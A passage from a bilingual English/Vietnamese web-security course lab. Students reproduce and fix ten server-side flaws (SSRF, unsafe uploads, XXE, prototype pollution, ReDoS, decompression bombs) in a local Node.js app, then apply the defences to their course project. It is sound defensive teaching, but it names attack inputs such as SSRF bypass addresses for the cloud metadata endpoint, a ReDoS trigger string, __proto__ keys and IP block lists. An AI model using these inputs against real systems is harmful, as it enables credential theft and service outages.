  <li><strong>Hit the live local HTTP server with <code>curl</code> on your own machine:</strong> Start the optional loopback server <code>node chay/sec-6-5-lab/04-server-http-cuc-bo.mjs</code> (listens strictly on <code>127.0.0.1:18566</code>), open a second terminal, and send real <code>curl</code> probes against <code>POST /api/preview-url</code> (decimal IP), <code>POST /api/import/xml</code> (XXE), <code>POST /api/preferences</code> (<code>__proto__</code>), and <code>GET /api/rooms/search?tag=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!</code>. Press <code>Ctrl+C</code> when done.</li>
  <li><strong>Add JPEG pixel-flood detection (<code>SOF0</code> / <code>SOF2</code> markers):</strong> Right now <code>createHardenedStorage</code> checks PNG <code>IHDR</code> dimensions. Extend it to scan JPEG frames for <code>0xFF 0xC0</code> (baseline) or <code>0xFF 0xC2</code> (progressive), read height at offset +5 and width at offset +7 (16-bit Big-Endian), reject JPEGs over 25 megapixels, and add Test #11 to prove it.</li>
  <li><strong>Test Node&apos;s built-in <code>--disable-proto=throw</code> flag:</strong> Run a quick command with <code>node --disable-proto=throw</code> against a snippet accessing <code>obj.__proto__</code> and verify how the runtime hardens legacy code while reminding yourself why <code>constructor.prototype</code> still requires <code>safeDeepMerge</code>.</li>
</ol>

<h3>🛠 Project Milestone 6 — Server-Side Ingestion Fortress for your course project</h3>
<p>Now apply all four Chapter 6 pillars directly to the course project topic you registered in <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a> and <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>. You will build a four-layer <strong>Server-Side Ingestion Fortress</strong> inside your repository, continuing directly from Milestones 1–5.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Outbound SSRF Guard</span><span class="lz-v">Wrap every server-side outbound HTTP call (webhooks, link previews, remote imports, payment callbacks) in a central <code>safeFetch</code> helper with exact allowlist or full CIDR + DNS <code>all:true</code> + IP pinning + no redirects + response byte cap + strict timeout.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Safe File Upload &amp; R2/S3 Ownership</span><span class="lz-v">Verify real magic bytes and image pixel limits, re-encode user images (or downgrade active types via <code>safePresignContentType</code>), store under server-generated UUID keys on a cookie-less bucket domain, serve with <code>nosniff</code> + <code>attachment</code>, enforce key ownership on <code>/complete</code>, and delete oversized orphans immediately.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Safe Parsers &amp; Prototype Hygiene</span><span class="lz-v">Disable XML DTDs/entities, use <code>JSON_SCHEMA</code> / <code>SafeConstructor</code> for YAML, eliminate unsafe deep-merge / dot-path assignment (blocking <code>__proto__</code>, <code>constructor</code>, <code>prototype</code>), validate request shapes strictly (Zod / Bean Validation), and verify HMAC signatures with <code>timingSafeEqual</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Resource &amp; Availability Caps</span><span class="lz-v">Audit every regex for catastrophic backtracking, enforce per-route JSON body limits (e.g. <code>64kb</code>, <code>inflate: false</code> unless bounded), cap JSON nesting depth, clamp pagination <code>limit</code> and batch arrays, configure HTTP/Nginx timeouts, and lock all four layers with automated CI tests.</span></div>
</div>

<h4>What Milestone 6 means for each suggested topic</h4>
<table>
  <thead>
    <tr><th>#</th><th>Course project topic</th><th>Concrete Milestone 6 hardening deliverables</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — University lab &amp; equipment booking API</strong></td><td>SSRF guard on partner poster/guide previews; magic-byte + pixel-cap + UUID R2 upload for lab reports &amp; <code>/complete</code> ownership check; DTD-free XML room schedule import &amp; safe preferences merge; linear tag search regex, bounded JSON ingestion &amp; clamped room pagination.</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Mini course platform &amp; assignment portal</strong></td><td>SSRF allowlist for course video/thumbnail imports; magic-byte verification &amp; <code>application/octet-stream</code> downgrade for student assignment uploads + orphan cleanup; safe Markdown/JSON metadata parsing without prototype pollution; bounded pagination on course/submission lists &amp; ReDoS-safe search.</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Campus points wallet &amp; mock checkout</strong></td><td>Strict allowlist + IP pinning on merchant webhook delivery URLs; receipt image magic-byte &amp; pixel-flood guard; HMAC-verified callback payloads checked with <code>timingSafeEqual</code> before JSON parsing; strict transaction history <code>limit</code> cap &amp; body-size ceiling.</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Q&amp;A social network &amp; Markdown notes</strong></td><td>Hardened link-preview fetcher blocking internal/cloud metadata &amp; redirects; avatar/attachment magic-byte check + image re-encoding + cookie-less storage domain; prototype-safe user settings merge; ReDoS-safe hashtag/mention regex &amp; bounded gzip/JSON ingestion.</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Clinic appointment &amp; patient records portal</strong></td><td>SSRF-free lab-partner report integration; PDF/image magic-byte check + strict patient prefix ownership on presigned medical report uploads; DTD-disabled XML/HL7 import &amp; safe deep-merge; bounded patient search pagination &amp; JSON depth cap.</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Group project file &amp; link sharing portal</strong></td><td>SSRF-protected &ldquo;import from URL&rdquo; flow; centralised <code>safePresignContentType()</code> downgrading HTML/SVG/JS/XML, Zip Slip protection on archive inspection, and <code>KEY_NOT_OWNED</code> + orphan deletion on <code>/complete</code>; prototype-safe share-policy merge; stream-bounded upload/gzip limits.</td></tr>
    <tr><td>7</td><td><strong>Self-chosen topic</strong></td><td>Apply all four layers to your outbound HTTP calls, file uploads/presigned flows, XML/YAML/JSON parsers, and regex/body/pagination endpoints; document any adaptations in <code>README.md</code>.</td></tr>
  </tbody>
</table>

<div class="callout ok">
  <p><strong>🎯 Done when (Milestone 6 Checklist):</strong></p>
  <ul>
    <li>Your repository implements centralised helpers for outbound requests (if any), file uploads/presign ownership, safe parsing, and body/regex/pagination limits, backed by an automated CI regression test suite covering all four pillars.</li>
    <li><code>docs/milestone-6-ingestion-fortress.md</code> lists every outbound fetch sink, upload path, parser, and regex/body limit audited in your codebase, with before/after test outputs.</li>
    <li>Push your commit or tag (for example <code>milestone-6-ingestion-fortress</code>) and submit the repository link + tag below.</li>
  </ul>
</div>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/sec-6-5-lab/01-starter-lo-hong.mjs</code> and confirm all 8 output lines reproducing the 10 Chapter 6 vulnerabilities on your machine.</li>
    <li>Create <code>chay/sec-6-5-lab/my-fix.mjs</code> implementing all 12 exported defence functions across the four pillars.</li>
    <li>Update line 21 of <code>chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> to import from <code>./my-fix.mjs</code> and run <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> until all 10 tests pass.</li>
    <li>Deliberately break one guard in <code>02-loi-giai-va-chuan.mjs</code> — for example temporarily remove <code>&apos;constructor&apos;</code> from <code>FORBIDDEN_PROTO_KEYS</code> or skip <code>objects.delete(cleanKey)</code> in <code>completePresignedUpload</code> — re-run <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> to watch the exact regression test turn red, then restore it.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> prints <code>tests 10</code>, <code>pass 10</code>, <code>fail 0</code> against your own <code>my-fix.mjs</code>, and you have verified that removing a single guard triggers an immediate test failure.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">SSRF (Server-Side Request Forgery)</span><span class="v">Vulnerability where an attacker tricks your server into issuing outbound requests to internal networks or cloud metadata endpoints like 169.254.169.254.</span></div>
  <div class="kv"><span class="k">DNS Rebinding &amp; IP Pinning</span><span class="v">TOCTOU attack flipping a domain&apos;s DNS answer from a public IP to a private IP between check and fetch; defeated by binding the socket directly to the validated IP.</span></div>
  <div class="kv"><span class="k">Magic Bytes (File Signature)</span><span class="v">Fixed binary header bytes at the start of a file (such as 89 50 4E 47 for PNG) used to verify real file format instead of trusting client extensions or Content-Type.</span></div>
  <div class="kv"><span class="k">Pixel Flood (Image Decompression Bomb)</span><span class="v">Tiny compressed image declaring huge pixel dimensions (e.g. 20000&times;20000) to exhaust gigabytes of server RAM when decoded.</span></div>
  <div class="kv"><span class="k">XXE (XML External Entity)</span><span class="v">Attack abusing XML DTD/ENTITY declarations to read local server files, trigger SSRF, or cause exponential Billion Laughs memory expansion.</span></div>
  <div class="kv"><span class="k">Prototype Pollution</span><span class="v">JavaScript vulnerability where attacker-controlled keys (__proto__, constructor.prototype) inject properties onto Object.prototype across the entire process.</span></div>
  <div class="kv"><span class="k">ReDoS (Regular Expression DoS)</span><span class="v">Catastrophic backtracking in NFA regex engines on crafted input, freezing the Node.js Event Loop or starving worker threads with a single tiny request.</span></div>
  <div class="kv"><span class="k">Bounded Stream Decompression</span><span class="v">Reading compressed HTTP/file streams chunk by chunk and aborting with 413 the moment expanded bytes cross a strict ceiling.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Chapter 6 secures everything crossing the server ingestion boundary: outbound fetches (SSRF), incoming files (uploads), structured data parsers (XML/YAML/JSON/prototype), and CPU/RAM/query resource ceilings (DoS).</li>
  <li>String denylists never stop SSRF: enforce <code>https:</code>, exact host allowlists, full CIDR checks on all DNS records, IP pinning against DNS rebinding, and no automatic redirects.</li>
  <li>Never trust client filenames, extensions, <code>Content-Type</code>, or declared sizes: verify magic bytes and image dimensions, store under UUID keys on isolated cookie-less object storage, downgrade active presign types, check key ownership, and delete oversized orphans.</li>
  <li>Disable XML <code>DOCTYPE</code>/<code>ENTITY</code> upfront, block <code>__proto__</code>/<code>constructor</code>/<code>prototype</code> with <code>Object.create(null)</code>, and verify HMAC signatures in constant time before trusting serialised state.</li>
  <li>Eliminate backtracking regexes, abort gzip bombs mid-stream, scan JSON nesting depth iteratively, and clamp pagination limits + filter arrays using <code>Set</code> lookups.</li>
  <li>Lock all four pillars behind automated regression tests so future refactors or endpoint additions can never silently re-open Chapter 6 bugs.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Official 2025 classification mapping Chapter 6 topics across A01 (Broken Access Control / SSRF), A02 (Security Misconfiguration / XXE), A06 (Insecure Design), A08 (Integrity / Deserialisation), and A10.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP SSRF Prevention Cheat Sheet</span><span class="lc-sub">Production checklist separating known-destination allowlists from arbitrary URL fetches, DNS rebinding protection, and egress isolation.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP File Upload Cheat Sheet</span><span class="lc-sub">Comprehensive guidance on magic bytes, image re-encoding, UUID naming, isolated storage domains, and safe download headers.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">OWASP XXE Prevention Cheat Sheet</span><span class="lc-sub">Exact DTD-disabling settings for Java DocumentBuilderFactory, Node.js XML parsers, and hidden XML formats like SVG and OOXML.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">OWASP Deserialization Cheat Sheet</span><span class="lc-sub">Best practices for pure-data formats, HMAC integrity checks, SnakeYAML SafeConstructor, and Java ObjectInputFilter.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">OWASP Denial of Service Cheat Sheet</span><span class="lc-sub">Defences against ReDoS, decompression bombs, deep JSON nesting, unbounded pagination, and Slowloris timeouts.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-6-6-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 6.6 — Chapter 6 Quiz (8 scenario questions)</span><span class="lc-sub">Test your reflexes on SSRF, safe uploads, XXE, Prototype Pollution, and self-inflicted DoS before moving to Chapter 7 (Secrets and configuration).</span></span>
</a>
<a class="link-card" href="/courses/object-storage">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Related course: Object Storage (Cloudflare R2)</span><span class="lc-sub">Go deeper into presigned URLs, bucket isolation, content-type hardening, orphan cleanup, and safe media delivery.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.5 · Lab &amp; Mốc dự án 6</span>
<h2>Phá, vá và chấm điểm một API nhập liệu phía máy chủ dính 10 lỗ hổng Chương 6 — rồi dựng Pháo đài Nhập liệu cho dự án của bạn</h2>
<p class="lead">Qua Bài 6.1 đến Bài 6.4, bạn đã thấy kẻ tấn công mượn chính máy chủ của bạn làm tay sai ra sao: bắt server gọi vào kho metadata đám mây bằng SSRF, lén nhét tệp chạy được qua cổng tải file, biến bộ phân tích XML/YAML/JSON thành vũ khí và đóng băng vòng lặp sự kiện (Event Loop) chỉ bằng một gói tin tí hon. Ở bài lab tổng hợp Chương 6 này, bạn ghép cả 4 trụ cột vào một phiếu việc thật: tái hiện đủ 10 lỗ hổng phía máy chủ trên ứng dụng LabFlow, vá sạch mà không làm gãy luồng hợp lệ, đạt trọn 10/10 trên bộ test chấm điểm tự động và hoàn thành Mốc dự án 6 cho đề tài xuyên suốt của mình.</p>

<h3>Bối cảnh &amp; phiếu việc thật: tăng cứng LabFlow Import &amp; Media Gateway trước ngày mở cửa</h3>
<p>Hãy tưởng tượng bạn bước vào sprint backend thứ hai trong nhóm làm <strong>LabFlow</strong> — cổng đặt phòng lab và thiết bị trường học. Để giảng viên nhập ảnh bìa lịch phòng từ đối tác, sinh viên nộp báo cáo lab dạng PDF/PNG, nhập lịch thiết bị từ tệp XML, lưu tuỳ chọn giao diện dạng JSON và lọc tìm phòng theo thẻ (tag), nhóm vừa hoàn thiện dịch vụ mới mang tên <strong>Import &amp; Media Gateway (Cổng Nhập liệu &amp; Đa phương tiện)</strong>. Ngay trước ngày ra mắt, đợt rà soát bảo mật mở một phiếu việc chặn phát hành (release-blocking ticket): dịch vụ đang dính <strong>10 lỗ hổng nhập liệu phía máy chủ (server-side ingestion vulnerabilities)</strong> trải đều cả 4 mảng SSRF, tải file lên, phân tích dữ liệu nguy hiểm và tự gây Từ chối dịch vụ (Denial of Service — DoS).</p>

<p>Bạn có thể hình dung 4 trụ cột phòng thủ này như <strong>4 trạm kiểm soát ở kho hậu cần một trường đại học</strong>. Trạm 1 (<strong>chống SSRF — giả mạo yêu cầu phía máy chủ</strong>) ngăn nhân viên lễ tân cầm mảnh giấy người lạ đưa rồi chạy thẳng vào phòng két nội bộ (<code>169.254.169.254</code> hay <code>127.0.0.1</code>) — kể cả khi địa chỉ được viết dưới dạng số thập phân hay giấu sau lệnh chuyển hướng <code>302</code>. Trạm 2 (<strong>tải file lên an toàn</strong>) đưa từng kiện hàng qua máy soi X-quang (chữ ký nhị phân magic bytes và kích thước điểm ảnh) thay vì tin cái nhãn dán ngoài hộp, đổi tên tệp độc hại thành mã tủ UUID do server sinh, kiểm tra đúng chủ kiện hàng lúc xác nhận và tiêu huỷ ngay kiện quá khổ. Trạm 3 (<strong>phân tích dữ liệu an toàn</strong>) từ chối mọi tờ khai XML giấu lệnh macro (<code>DOCTYPE</code>/<code>ENTITY</code>), canh gác bản thiết kế gốc dùng chung (<code>Object.prototype</code>) khỏi hành vi đánh tráo khoá, và soi dấu niêm phong mật mã HMAC trước khi tin dữ liệu trạng thái. Trạm 4 (<strong>giới hạn chống tự gây DoS</strong>) đảm bảo không một vị khách nào có thể nhốt nhân viên thu ngân duy nhất vào mê cung câu đố regex quay lui, kích nổ viên nén bọt xốp trong RAM, gửi JSON lồng 200 tầng hay đòi xuất 999.999 bản ghi trong một lượt gọi.</p>

<div class="callout warn">
  <p><strong>Luật đạo đức &amp; an toàn:</strong> Mọi mô phỏng tấn công trong bài lab này đều chạy hoàn toàn trong tiến trình Node.js cục bộ hoặc trên máy chủ vòng lặp (loopback) của chính bạn tại <code>127.0.0.1</code>. Tuyệt đối không gửi payload SSRF, tệp tải lên độc hại, XXE, prototype pollution, chuỗi ReDoS hay bom gzip tới bất kỳ trang web, API hay máy chủ cloud nào bạn không sở hữu hoặc không có văn bản cho phép.</p>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-5-lab-a1.webp" alt="Minh hoạ cổng phòng thủ nhập liệu phía máy chủ bốn trụ cột của Chương 6: cổng danh sách trắng và ghim IP chống SSRF chặn mũi tên quay ngược vào kho metadata nội bộ, máy soi X-quang kiểm tra chữ ký nhị phân thật trước khi đưa tệp vào kho lưu trữ tách biệt, bộ phân tích an toàn chặn thực thể ngoài và bảo vệ bản thiết kế gốc nguyên mẫu, cùng van áp suất chặn mê cung quay lui ReDoS và bom giải nén làm nghẽn băng chuyền máy chủ."></p>
<p>Hình minh hoạ trên cho thấy 4 trạm gác khớp chặt với nhau: yêu cầu gọi ra ngoài đi qua cổng danh sách trắng kèm ghim IP, byte tệp tải lên được soi X-quang và cách ly vào kho lưu trữ đối tượng có kiểm chủ sở hữu, bộ phân tích từ chối thực thể ngoài và khoá nguyên mẫu, còn các trần CPU/RAM/phân trang giữ dịch vụ luôn sống khoẻ.</p>

<div class="lz-map">
  <div class="lz-node">
    <span class="lz-badge">1</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 1 · Phòng thủ SSRF (Bài 6.1 · Test #1–#2)</div>
      <div class="lz-nsub">Chỉ cho phép <code>https:</code>, danh sách trắng tên miền chính xác, chặn toàn bộ dải IP nội bộ/loopback/link-local/CGNAT/ULA/NAT64 (IPv4 &amp; IPv6) cùng IP biến thể (<code>2852039166</code>, <code>127.1</code>, <code>[::ffff:169.254.169.254]</code>), cấm chuyển hướng <code>3xx</code>, kiểm hết bản ghi DNS và ghim IP chống DNS Rebinding.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">2</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 2 · Tải file lên an toàn (Bài 6.2 · Test #3–#5)</div>
      <div class="lz-nsub">Soi chữ ký nhị phân thật (magic bytes PNG/JPEG/PDF), chặn SVG/HTML/ZIP giả dạng, thay tên tệp client (<code>../../</code>, ký tự đảo chiều Unicode RTL) bằng khoá UUID phía server, chặn bom điểm ảnh PNG IHDR, hạ kiểu chủ động trong presign bằng <code>safePresignContentType</code>, kiểm chủ sở hữu (<code>403 KEY_NOT_OWNED</code>) và xoá ngay object quá cỡ.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">3</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 3 · Phân tích an toàn: XXE, Prototype Pollution &amp; HMAC (Bài 6.3 · Test #6–#7)</div>
      <div class="lz-nsub">Từ chối <code>&lt;!DOCTYPE</code> và <code>&lt;!ENTITY</code> từ cửa (chặn cả XXE lẫn bom thực thể Billion Laughs), chặn <code>__proto__</code>, <code>constructor</code> và <code>prototype</code> ở mọi tầng trong <code>safeDeepMerge</code> với <code>Object.create(null)</code>, và xác minh HMAC-SHA256 bằng <code>crypto.timingSafeEqual</code> trước khi giải mã trạng thái ký số.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">4</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 4 · Chống tự gây DoS (Bài 6.4 · Test #8–#10)</div>
      <div class="lz-nsub">Thay regex quay lui hàm mũ bằng regex tuyến tính + trần độ dài, ngắt sớm luồng giải nén <code>gunzip</code> (<code>413</code>), quét độ sâu JSON bằng vòng lặp trước khi gọi <code>JSON.parse</code> (tránh tràn stack <code>RangeError</code> ở các hàm đệ quy xử lý phía sau và ngốn RAM), kẹp trần phân trang <code>[1..50]</code>, giới hạn mảng lọc và tra cứu bằng <code>Set</code> (<code>O(n+m)</code>) thay cho <code>Array.includes</code> lồng nhau.</div>
    </div>
  </div>
</div>

<h3>Yêu cầu bài lab (theo thứ tự)</h3>
<p>Toàn bộ tệp lab nằm trong thư mục <code>chay/sec-6-5-lab/</code> và chạy thuần trên Node.js 22+ không cần cài thêm bất kỳ gói npm nào. Bạn hãy tạo tệp <code>chay/sec-6-5-lab/my-fix.mjs</code> xuất đủ 12 hàm được bộ chấm điểm gọi tới (<code>isBlockedIp</code>, <code>safeFetchPreview</code>, <code>detectRealFileType</code>, <code>safePresignContentType</code>, <code>createHardenedStorage</code>, <code>parseScheduleXmlSafe</code>, <code>safeDeepMerge</code>, <code>signStatePayload</code>, <code>verifySignedState</code>, <code>validateTagSafe</code>, <code>ingestJsonPayloadSafe</code>, <code>listRoomsSafe</code>), và hoàn thiện đủ 10 yêu cầu đánh số sau:</p>

<ol>
  <li><strong>Khoá giao thức, danh sách trắng &amp; toàn bộ dải IP nội bộ chống SSRF (Test #1):</strong> Chỉ cho phép <code>https:</code> ở cổng chuẩn <code>443</code> và không có thông tin đăng nhập nhúng trong URL; chặn IP trực tiếp (kể cả số thập phân <code>2852039166</code>, viết tắt <code>127.1</code> và IPv6 ánh xạ IPv4 <code>[::ffff:169.254.169.254]</code>) với mã <code>403</code>; chỉ cho qua tên miền khớp chính xác <code>new Set([&apos;docs.labflow.vn&apos;, &apos;cdn.partner-edu.example&apos;])</code>; hàm <code>isBlockedIp()</code> phải chặn đủ loopback, mạng riêng RFC 1918, CGNAT (<code>100.64.0.0/10</code>), link-local/IMDS (<code>169.254.0.0/16</code>), IPv6 <code>::1</code>, ULA (<code>fc00::/7</code>), link-local (<code>fe80::/10</code>), IPv4-mapped <code>::ffff:0:0/96</code> và NAT64 <code>64:ff9b::/96</code> (xem khung giải nghĩa nhanh ngay bên dưới).</li>
  <li><strong>Cấm chuyển hướng 302, kiểm đủ bản ghi DNS &amp; ghim IP chống DNS Rebinding (Test #2):</strong> Gọi <code>resolveAllDns(hostname)</code> đúng một lần, từ chối ngay bằng <code>403 SSRF_BLOCKED_RESOLVED_IP</code> nếu có <em>bất kỳ</em> IP nào nằm trong dải cấm, truyền thẳng <code>pinnedIp</code> đã duyệt kèm <code>redirect: &apos;manual&apos;</code> xuống <code>transport</code> (chặn DNS Rebinding lật sang <code>127.0.0.1</code> ở lần phân giải thứ hai), và từ chối mọi phản hồi <code>3xx</code> bằng <code>403 SSRF_REDIRECT_FORBIDDEN</code>.</li>
  <li><strong>Kiểm chữ ký nhị phân (Magic Bytes) &amp; sinh khoá UUID (Test #3):</strong> Kiểm tra các byte mở đầu trong <code>detectRealFileType(buf)</code> để nhận đúng PNG thật (<code>89 50 4E 47 0D 0A 1A 0A</code>), JPEG (<code>FF D8 FF</code>) và PDF (<code>%PDF-</code>); nhận diện rõ tệp nén ZIP/DOCX/JAR (<code>50 4B 03 04</code>) và từ chối bằng <code>415 ARCHIVE_NOT_ALLOWED</code>; chặn SVG/HTML giả dạng với mã <code>415</code>; bỏ hoàn toàn tên tệp client gửi lên (triệt tiêu <code>../../</code> và ký tự đảo chiều Unicode RTL <code>&#92;u202E</code>) để lưu bằng khoá <code>uploads/&lt;userId&gt;/&lt;uuid&gt;.&lt;ext&gt;</code>.</li>
  <li><strong>Chặn bom điểm ảnh PNG (Pixel Flood), kiểm byte thực &amp; hạ kiểu tải lên chủ động (Test #4):</strong> Bỏ qua kích thước client tự khai, kiểm trực tiếp <code>buffer.length</code> so với <code>MAX_UPLOAD_BYTES</code> (2 MB); đọc chiều rộng &times; chiều cao từ khối <code>IHDR</code> của PNG và chặn ảnh vượt quá <code>25.000.000</code> pixel bằng <code>413 PIXEL_FLOOD_BLOCKED</code>; trả header <code>X-Content-Type-Options: nosniff</code> và <code>Content-Disposition: attachment</code>; đồng thời hàm <code>safePresignContentType()</code> phải hạ các kiểu/đuôi chủ động HTML, SVG, JS và XML về <code>application/octet-stream</code>.</li>
  <li><strong>Kiểm chủ sở hữu ở <code>/complete</code> &amp; xoá ngay object quá cỡ (Test #5):</strong> Kiểm tra khoá đối tượng gửi lên phải bắt đầu bằng <code>uploads/&lt;callerId&gt;/</code> và không chứa <code>..</code> (sai thì trả <code>403 KEY_NOT_OWNED</code>); nếu object trong kho vượt <code>MAX_UPLOAD_BYTES</code>, xoá ngay khỏi kho lưu trữ và trả <code>413 UPLOAD_TOO_LARGE_DELETED</code> kèm <code>deletedOrphan: true</code>.</li>
  <li><strong>Chặn XXE &amp; XML Bomb (Test #6):</strong> Trong <code>parseScheduleXmlSafe(xmlText)</code>, áp trần 32 KB và từ chối mọi khai báo <code>&lt;!DOCTYPE</code> hoặc <code>&lt;!ENTITY</code> bằng mã <code>400 ERR_XML_DTD_FORBIDDEN</code> trước khi trích xuất <code>&lt;room&gt;</code>; với tệp XML sạch không thực thể thì trả <code>200</code> cùng mã phòng.</li>
  <li><strong>Chặn Prototype Pollution &amp; xác minh trạng thái ký HMAC (Test #7):</strong> Trong <code>safeDeepMerge(target, source)</code>, chặn <code>__proto__</code>, <code>constructor</code> và <code>prototype</code> ở mọi tầng đệ quy bằng cách ném lỗi <code>ERR_PROTOTYPE_POLLUTION_BLOCKED</code>, tạo đối tượng con bằng <code>Object.create(null)</code> và giới hạn độ sâu; trong <code>verifySignedState(token, secret)</code>, xác minh chữ ký HMAC-SHA256 bằng <code>crypto.timingSafeEqual</code> (so độ dài byte trước) rồi mới gọi <code>JSON.parse</code>.</li>
  <li><strong>Chống ReDoS (Test #8):</strong> Trong <code>validateTagSafe(rawTag)</code>, chặn chuỗi rỗng hoặc dài quá <code>64</code> ký tự trước khi đụng tới regex, và thay bộ định lượng lồng nhau <code>^([a-zA-Z0-9]+)+&#36;</code> bằng mẫu tuyến tính <code>^[a-zA-Z0-9]+(?:-[a-zA-Z0-9]+)*&#36;</code> để chuỗi độc hại (<code>&apos;a&apos;.repeat(35) + &apos;!&apos;</code>) chạy xong dưới 5 ms.</li>
  <li><strong>Ngắt sớm bom giải nén Gzip &amp; chặn JSON lồng sâu không đệ quy (Test #9):</strong> Trong <code>ingestJsonPayloadSafe()</code>, cho luồng gzip chạy qua <code>zlib.createGunzip()</code> và ngắt ngay bằng <code>413 ERR_DECOMPRESSED_TOO_LARGE</code> ngay khi số byte bung ra vượt <code>16 KB</code>; trước khi gọi <code>JSON.parse</code>, quét độ sâu ngoặc bằng vòng lặp (không đệ quy, bỏ qua dấu ngoặc nằm trong chuỗi) và chặn mọi JSON sâu quá <code>16</code> tầng bằng <code>400 ERR_JSON_TOO_DEEP</code> (chặn sớm để JSON lồng cực sâu không ngốn RAM và không làm tràn ngăn xếp với lỗi <code>RangeError</code> ở các hàm đệ quy xử lý phía sau như deep-merge hay validator — bản thân <code>JSON.parse</code> của V8 chạy bằng vòng lặp từ V8 7.6).</li>
  <li><strong>Kẹp trần phân trang &amp; lọc <code>O(n+m)</code> bằng <code>Set</code> (Test #10):</strong> Trong <code>listRoomsSafe(rooms, opts)</code>, từ chối mảng lọc vượt quá <code>20</code> thẻ (<code>400 TOO_MANY_FILTER_TAGS</code>), kẹp chặt <code>limit</code> vào đoạn <code>[1..50]</code> (mặc định <code>20</code>), và đổi <code>wantedTags</code> sang <code>Set</code> để mỗi bước tra cứu chỉ tốn <code>O(1)</code> thay vì <code>Array.includes</code> lồng nhau.</li>
</ol>

<div class="callout ok">
  <p><strong>Giải nghĩa nhanh cho Yêu cầu 1 (CIDR &amp; các dải IP phải chặn):</strong></p>
  <ul>
    <li><strong>Ký hiệu CIDR (ví dụ <code>/10</code>, <code>/16</code>):</strong> Con số sau dấu gạch chéo cho biết cần khớp bao nhiêu bit đầu của địa chỉ IP. Ví dụ, <code>100.64.0.0/10</code> khớp mọi địa chỉ IPv4 có chung 10 bit đầu (từ <code>100.64.0.0</code> tới <code>100.127.255.255</code>).</li>
    <li><strong>CGNAT (<code>100.64.0.0/10</code>, RFC 6598):</strong> Dải địa chỉ nội bộ dùng chung của nhà mạng (Carrier-Grade NAT), VPC đám mây và mạng VPN/container (như Tailscale) — không bao giờ là trang web công khai để server đi gọi hộ.</li>
    <li><strong>Link-local (<code>169.254.0.0/16</code>, <code>fe80::/10</code>) &amp; IMDS (<code>169.254.169.254</code>):</strong> Địa chỉ chỉ có hiệu lực trên đoạn mạng cục bộ nối thẳng vào máy. Riêng trên AWS, GCP và Azure, <code>169.254.169.254</code> là nơi đặt <strong>Instance Metadata Service (IMDS)</strong> — dịch vụ để máy ảo đám mây lấy thông tin cấu hình và khoá IAM tạm.</li>
    <li><strong>ULA (<code>fc00::/7</code>):</strong> Unique Local Addresses — tương đương &ldquo;IP riêng&rdquo; RFC 1918 (<code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code>) nhưng dành cho IPv6, dùng cho dịch vụ nội bộ.</li>
